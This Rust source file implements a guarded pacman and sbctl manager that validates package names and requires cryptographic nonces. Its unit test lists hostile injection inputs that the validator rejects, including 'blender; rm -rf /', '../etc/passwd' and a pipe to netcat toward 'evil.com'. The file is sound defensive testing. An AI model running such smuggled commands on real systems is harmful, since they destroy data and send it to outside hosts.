//! Ring 3 Guarded Arch `pacman` & `sbctl` Secure Boot Manager
//! (`LiraiOS-Plan.md` Section 0 #2/#8, Section 3, Step 2, Step 5).
//!
//! Security Invariants:
//! - Every package name is validated against a strict Arch PKGBUILD regex
//!   (`^[a-z0-9@._+-]+$`, never starting with `-` or `.`, no `..`, max 128 chars)
//!   to eliminate shell & CLI argument injection.
//! - Every mutating operation (`pacman -S`, `pacman -Rs`, `sbctl sign-all`) requires
//!   a verified, single-use Ring 3 cryptographic [`PhysicalNonce`].
//! - Commands are invoked directly via `std::process::Command` with explicit `--` option
//!   terminators (never through `/bin/sh -c`).

use std::sync::{Arc, Mutex};

use lirai_proto::PhysicalNonce;
use regex::Regex;
use thiserror::Error;

use crate::guard::{NonceError, NonceManager};

/// Errors returned by [`PkgRootManager`].
#[derive(Debug, Error)]
pub enum PkgError {
    #[error("Package list must not be empty")]
    EmptyPackageList,

    #[error("Invalid or unsafe package name '{0}' rejected by sanitizer")]
    InvalidPackageName(String),

    #[error("Ring 3 physical confirmation nonce rejected: {0}")]
    NonceInvalid(#[from] NonceError),

    #[error("Package manager backend error: {0}")]
    BackendFailed(String),

    #[error("I/O error: {0}")]
    Io(#[from] std::io::Error),
}

/// Output returned after running a `pacman` or `sbctl` operation.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PkgCommandOutput {
    pub success: bool,
    pub output: String,
}

/// Result of verifying UKI/kernel Secure Boot signatures via `sbctl verify`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SbctlVerifyReport {
    pub all_signed: bool,
    pub raw_output: String,
}

/// Pluggable backend for `pacman` & `sbctl` execution.
pub trait PkgCommandBackend: Send + Sync {
    fn pacman_install(&self, packages: &[String]) -> Result<PkgCommandOutput, PkgError>;
    fn pacman_remove(&self, packages: &[String]) -> Result<PkgCommandOutput, PkgError>;
    fn sbctl_verify(&self) -> Result<SbctlVerifyReport, PkgError>;
    fn sbctl_sign_all(&self) -> Result<PkgCommandOutput, PkgError>;
}

/// Authentic Linux `pacman` and `sbctl` CLI backend (direct argv execution, zero shell).
#[derive(Debug, Default, Clone)]
pub struct LinuxPacmanBackend;

impl PkgCommandBackend for LinuxPacmanBackend {
    fn pacman_install(&self, packages: &[String]) -> Result<PkgCommandOutput, PkgError> {
        #[cfg(target_os = "linux")]
        {
            let out = std::process::Command::new("pacman")
                .args(["-S", "--noconfirm", "--needed", "--"])
                .args(packages)
                .output()?;
            let combined = format!(
                "{}{}",
                String::from_utf8_lossy(&out.stdout),
                String::from_utf8_lossy(&out.stderr)
            );
            Ok(PkgCommandOutput {
                success: out.status.success(),
                output: combined.trim().to_string(),
            })
        }
        #[cfg(not(target_os = "linux"))]
        {
            let _ = packages;
            Err(PkgError::BackendFailed(
                "LinuxPacmanBackend requires an Arch Linux host with pacman".to_string(),
            ))
        }
    }

    fn pacman_remove(&self, packages: &[String]) -> Result<PkgCommandOutput, PkgError> {
        #[cfg(target_os = "linux")]
        {
            let out = std::process::Command::new("pacman")
                .args(["-Rs", "--noconfirm", "--"])
                .args(packages)
                .output()?;
            let combined = format!(
                "{}{}",
                String::from_utf8_lossy(&out.stdout),
                String::from_utf8_lossy(&out.stderr)
            );
            Ok(PkgCommandOutput {
                success: out.status.success(),
                output: combined.trim().to_string(),
            })
        }
        #[cfg(not(target_os = "linux"))]
        {
            let _ = packages;
            Err(PkgError::BackendFailed(
                "LinuxPacmanBackend requires an Arch Linux host with pacman".to_string(),
            ))
        }
    }

    fn sbctl_verify(&self) -> Result<SbctlVerifyReport, PkgError> {
        #[cfg(target_os = "linux")]
        {
            let out = std::process::Command::new("sbctl").arg("verify").output()?;
            let raw = format!(
                "{}{}",
                String::from_utf8_lossy(&out.stdout),
                String::from_utf8_lossy(&out.stderr)
            );
            Ok(SbctlVerifyReport {
                all_signed: out.status.success() && !raw.contains("is not signed"),
                raw_output: raw.trim().to_string(),
            })
        }
        #[cfg(not(target_os = "linux"))]
        {
            Err(PkgError::BackendFailed(
                "LinuxPacmanBackend requires an Arch Linux host with sbctl".to_string(),
            ))
        }
    }

    fn sbctl_sign_all(&self) -> Result<PkgCommandOutput, PkgError> {
        #[cfg(target_os = "linux")]
        {
            let out = std::process::Command::new("sbctl")
                .arg("sign-all")
                .output()?;
            let raw = format!(
                "{}{}",
                String::from_utf8_lossy(&out.stdout),
                String::from_utf8_lossy(&out.stderr)
            );
            Ok(PkgCommandOutput {
                success: out.status.success(),
                output: raw.trim().to_string(),
            })
        }
        #[cfg(not(target_os = "linux"))]
        {
            Err(PkgError::BackendFailed(
                "LinuxPacmanBackend requires an Arch Linux host with sbctl".to_string(),
            ))
        }
    }
}

/// Cross-platform mock backend recording executed package operations for native tests.
#[derive(Debug, Default)]
pub struct MockPkgBackend {
    pub history: Mutex<Vec<String>>,
    pub sbctl_signed: Mutex<bool>,
}

impl MockPkgBackend {
    #[must_use]
    pub fn new() -> Self {
        Self {
            history: Mutex::new(Vec::new()),
            sbctl_signed: Mutex::new(true),
        }
    }

    #[must_use]
    pub fn recorded_commands(&self) -> Vec<String> {
        self.history.lock().expect("history mutex").clone()
    }
}

impl PkgCommandBackend for MockPkgBackend {
    fn pacman_install(&self, packages: &[String]) -> Result<PkgCommandOutput, PkgError> {
        let cmd = format!("pacman -S --noconfirm --needed -- {}", packages.join(" "));
        self.history.lock().expect("history mutex").push(cmd.clone());
        Ok(PkgCommandOutput {
            success: true,
            output: format!("installed: {}", packages.join(", ")),
        })
    }

    fn pacman_remove(&self, packages: &[String]) -> Result<PkgCommandOutput, PkgError> {
        let cmd = format!("pacman -Rs --noconfirm -- {}", packages.join(" "));
        self.history.lock().expect("history mutex").push(cmd.clone());
        Ok(PkgCommandOutput {
            success: true,
            output: format!("removed: {}", packages.join(", ")),
        })
    }

    fn sbctl_verify(&self) -> Result<SbctlVerifyReport, PkgError> {
        let signed = *self.sbctl_signed.lock().expect("sbctl mutex");
        self.history
            .lock()
            .expect("history mutex")
            .push("sbctl verify".to_string());
        Ok(SbctlVerifyReport {
            all_signed: signed,
            raw_output: if signed {
                "/boot/vmlinuz-linux-zen is signed".to_string()
            } else {
                "/boot/vmlinuz-linux-zen is not signed".to_string()
            },
        })
    }

    fn sbctl_sign_all(&self) -> Result<PkgCommandOutput, PkgError> {
        *self.sbctl_signed.lock().expect("sbctl mutex") = true;
        self.history
            .lock()
            .expect("history mutex")
            .push("sbctl sign-all".to_string());
        Ok(PkgCommandOutput {
            success: true,
            output: "signed all EFI binaries".to_string(),
        })
    }
}

/// Ring 3 guarded Arch package & Secure Boot manager.
pub struct PkgRootManager {
    nonces: Arc<NonceManager>,
    backend: Arc<dyn PkgCommandBackend>,
    pkg_regex: Regex,
}

impl std::fmt::Debug for PkgRootManager {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("PkgRootManager").finish_non_exhaustive()
    }
}

impl PkgRootManager {
    #[must_use]
    pub fn new(nonces: Arc<NonceManager>, backend: Arc<dyn PkgCommandBackend>) -> Self {
        Self {
            nonces,
            backend,
            // Official Arch PKGBUILD `pkgname` character set anchored start-to-end.
            pkg_regex: Regex::new(r"^[a-z0-9@][a-z0-9@._+-]{0,127}$")
                .expect("valid arch pkgname regex"),
        }
    }

    /// Validates that every package name strictly complies with Arch naming rules
    /// and cannot inject CLI flags or shell commands.
    pub fn sanitize_packages(&self, packages: &[String]) -> Result<(), PkgError> {
        if packages.is_empty() {
            return Err(PkgError::EmptyPackageList);
        }
        for pkg in packages {
            if pkg.is_empty()
                || pkg.len() > 128
                || pkg.starts_with('-')
                || pkg.starts_with('.')
                || pkg.contains("..")
                || !self.pkg_regex.is_match(pkg)
            {
                return Err(PkgError::InvalidPackageName(pkg.clone()));
            }
        }
        Ok(())
    }

    /// Installs sanitized Arch packages via `pacman` after verifying & consuming a Ring 3 nonce.
    pub fn install(
        &self,
        packages: &[String],
        physical_nonce: &PhysicalNonce,
    ) -> Result<PkgCommandOutput, PkgError> {
        self.sanitize_packages(packages)?;
        self.nonces.verify_and_consume(physical_nonce, None)?;
        self.backend.pacman_install(packages)
    }

    /// Removes sanitized Arch packages via `pacman` after verifying & consuming a Ring 3 nonce.
    pub fn remove(
        &self,
        packages: &[String],
        physical_nonce: &PhysicalNonce,
    ) -> Result<PkgCommandOutput, PkgError> {
        self.sanitize_packages(packages)?;
        self.nonces.verify_and_consume(physical_nonce, None)?;
        self.backend.pacman_remove(packages)
    }

    /// Verifies Secure Boot signing status of `linux-zen` / UKI via `sbctl verify` (read-only).
    pub fn verify_secure_boot(&self) -> Result<SbctlVerifyReport, PkgError> {
        self.backend.sbctl_verify()
    }

    /// Signs EFI binaries via `sbctl sign-all` (Ring 3 nonce required).
    pub fn sign_secure_boot(
        &self,
        physical_nonce: &PhysicalNonce,
    ) -> Result<PkgCommandOutput, PkgError> {
        self.nonces.verify_and_consume(physical_nonce, None)?;
        self.backend.sbctl_sign_all()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn sanitizes_package_names_and_enforces_ring3_nonce() {
        let nonces = Arc::new(NonceManager::new_random());
        let backend = Arc::new(MockPkgBackend::new());
        let mgr = PkgRootManager::new(nonces.clone(), backend.clone());

        // Malicious / injection package names MUST be rejected.
        for bad in [
            "blender; rm -rf /",
            "$(whoami)",
            "--hookdir=/tmp/evil",
            "-U",
            "../etc/passwd",
            "pkg | nc evil.com 4444",
            "UPPERCASE_INVALID",
            "",
        ] {
            let n = nonces.issue("req-bad", "sess-pkg");
            assert!(
                matches!(
                    mgr.install(&[bad.to_string()], &n),
                    Err(PkgError::InvalidPackageName(_))
                ),
                "expected '{bad}' to be rejected"
            );
        }

        // Valid packages + invalid HMAC nonce MUST be rejected.
        let mut forged = nonces.issue("req-forged", "sess-pkg");
        forged.hmac_hex = "ff".repeat(32);
        assert!(matches!(
            mgr.install(&["blender".into(), "linux-zen".into()], &forged),
            Err(PkgError::NonceInvalid(NonceError::InvalidSignature))
        ));

        // Valid packages + valid Ring 3 nonce SUCCEEDS once.
        let valid = nonces.issue("req-ok", "sess-pkg");
        let res = mgr
            .install(&["blender".into(), "g++".into(), "linux-zen".into()], &valid)
            .expect("valid package install");
        assert!(res.success);
        assert!(res.output.contains("blender"));

        // Replay of the same nonce MUST fail!
        assert!(matches!(
            mgr.remove(&["blender".into()], &valid),
            Err(PkgError::NonceInvalid(NonceError::Replayed))
        ));

        // sbctl verify works cleanly.
        let sb = mgr.verify_secure_boot().expect("sbctl verify");
        assert!(sb.all_signed);
        assert!(sb.raw_output.contains("linux-zen"));
    }
}
